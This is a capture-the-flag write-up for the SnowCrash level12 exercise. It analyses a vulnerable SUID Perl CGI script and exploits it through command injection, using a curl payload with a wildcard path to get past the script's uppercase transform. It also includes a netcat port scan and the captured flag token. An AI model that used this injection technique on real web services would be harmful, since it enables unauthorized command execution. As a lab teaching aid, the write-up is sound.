# Abstract

```console
level12@SnowCrash:~$ echo "getflag > /tmp/flag" > /tmp/FILE
level12@SnowCrash:~$ chmod 777 /tmp/FILE
level12@SnowCrash:~$ curl 'http://localhost:4646/level12.pl?x=$(/*/file)'
level12@SnowCrash:~$ cat /tmp/flag
Check flag.Here is your token : g1qKMiRpXf53AWhDaU7FEkczr
```

***

# Steps
## Initital indications

```console
level12@SnowCrash:~$ ls -l
total 4
-rwsr-sr-x+ 1 flag12 level12 464 Mar  5  2016 level12.pl
```

```console
level12@SnowCrash:~$ find / -user flag12 -print 2>/dev/null
/var/www/level12
/var/www/level12/level12.pl
/rofs/var/www/level12
/rofs/var/www/level12/level12.pl
```
When running ls we can find a file called level12.pl with SUID bit and owner flag12. .pl is the file extension for [Perl scripts](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#phpperllua-scripting). Opening the file shows the following code:

```shell
#!/usr/bin/env perl
# localhost:4646
use CGI qw{param};
print "Content-type: text/html\n\n";

sub t {
  $nn = $_[1];
  $xx = $_[0];
  $xx =~ tr/a-z/A-Z/;
  $xx =~ s/\s.*//;
  @output = `egrep "^$xx" /tmp/xd 2>&1`;
  foreach $line (@output) {
      ($f, $s) = split(/:/, $line);
      if($s =~ $nn) {
          return 1;
      }
  }
  return 0;
}

sub n {
  if($_[0] == 1) {
      print("..");
  } else {
      print(".");
  }
}

n(t(param("x"), param("y")));
```

When executing it with `./level12.pl`, we can see the following in the terminal:
```console
Content-type: text/html

..level12@SnowCrash:~$
```

The two dots `..` indicate that the script was already fully executed. 

If we summarize the information gained so far (Perl script, flag12 ownership of var/www folders, script with html and port mention and SUID bit with owner flag12), it seems reasonable to assume that we are dealing with a web-based vulnerability here that we can exploit. Also **port 4646** is mentioned in the script. We should check, if it is open.

## Further indications

Port scanning with [netcat](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#netcat) leads to following information:

```console
level12@SnowCrash:~$ nc -z -v 192.168.178.45 1-10000 2>&1 | grep "succeeded"
Connection to 192.168.178.45 80 port [tcp/http] succeeded!
Connection to 192.168.178.45 4242 port [tcp/*] succeeded!
Connection to 192.168.178.45 4646 port [tcp/*] succeeded!
Connection to 192.168.178.45 4747 port [tcp/*] succeeded!
```
As expected **port 4646***is open.
This means that we should be able to reach our script via **port 4646**. Let's have a look on what can be done with the script and find the vulnerability.

## Script analysis

The line with `use CGI qw{param};` allows us to use parameters with perl CGI (Common Gateway Interface). Arguments can be passed with `?ARGUMENT=XXX` in the URL as query parameters. [[1]](https://www.cs.ait.ac.th/~on/O/oreilly/perl/learn32/ch18_04.htm), [[2]](https://en.wikipedia.org/wiki/URL)

Let us now analyze if and how the parameter are used in the script. `n(t(param("x"), param("y")));` uses the CGI param() function previously loaded, so that our arguments need to be called `x` and `y` in the URL to be assigned correctly.

With that the subroutine `t` is called whose return is the argument for subroutine `n`. [[3]](https://perldoc.perl.org/perlsub), [[4]](https://perldoc.perl.org/functions/sub)

The return values of the subroutines are not relevant for us. The injection of a command can take place at the following line containing the following script part `egrep "^$xx" /tmp/xd 2>&1`, to be more specific `$xx`.
A simple file with the content `getflag > /tmp/file` should be sufficient. 

But how to name the file and the respective variable input `x`, so that the injected command will be executed?

We have to reverse the transformation of `$xx` to where we pass it as the first parameter `x`.

Here we have a substitution regex `s/PATTERN/SUBSTITUTE`, that searches for `PATTERN` and replaces it with `SUBSTITUTE`. 
The pattern is as follows:
* `\s` matches any whitespace character (equivalent to [\r\n\t\f\v ])
* `.` matches any character (except for line terminators)
* `*` matches the previous token between zero and unlimited times, as many times as possible, giving back as needed (greedy). [[5]](https://regex101.com/)

As `PATTERN` only matches when there is a whitespace character in the file name and then replaces everything that follows afterwards with an empty string (or short: deletes everything), we just need to have a file name without whitespaces. As this in general is not a good thing to do, this line is not affecting us. [[6]](https://perldoc.perl.org/perlrequick)

```shell
  $xx =~ s/\s.*//;
```

The following line transforms (`tr`) all lower letters (`a-z`) of the given string variable into upper ones (`A-Z`). [[7]](https://www.geeksforgeeks.org/perl-tr-operator/)

`=~` is the operator testing a regular expression in perl. [[8]](https://stackoverflow.com/questions/10019049/what-does-do-in-perl)

```shell
  $xx =~ tr/a-z/A-Z/;
```

So whatever `x` we enter, it will be transformed to upper case. Our filename therefore needs to uppercase too.

## Command injection

Putting it all together, we need a file for the command injection that doesn't contain lower case characters in its name (`FILE`). The output of the command injection should be stored in a dedicated file (`flag`).

```console
level12@SnowCrash:~$ echo "getflag > /tmp/flag" > /tmp/FILE
level12@SnowCrash:~$ chmod 777 /tmp/FILE
```

Then we just pass the file name as argument in a `curl` command call or a browser call and the injected command `getflag` should be executed.

```console
level12@SnowCrash:~$ curl 'http://localhost:4646/level12.pl?x=$(/*/file)'
```

Now we just need to print the content:
```console
level12@SnowCrash:~$ cat /tmp/flag
Check flag.Here is your token : g1qKMiRpXf53AWhDaU7FEkczr
```


***

# Sources

[1] https://www.cs.ait.ac.th/~on/O/oreilly/perl/learn32/ch18_04.htm

[2] https://en.wikipedia.org/wiki/URL

[3] https://perldoc.perl.org/perlsub

[4] https://perldoc.perl.org/functions/sub

[5] https://regex101.com/

[6] https://perldoc.perl.org/perlrequick

[7] https://www.geeksforgeeks.org/perl-tr-operator/

[8] https://stackoverflow.com/questions/10019049/what-does-do-in-perl

***

# Appendix

https://tldp.org/LDP/abs/html/x17129.html#CARETREF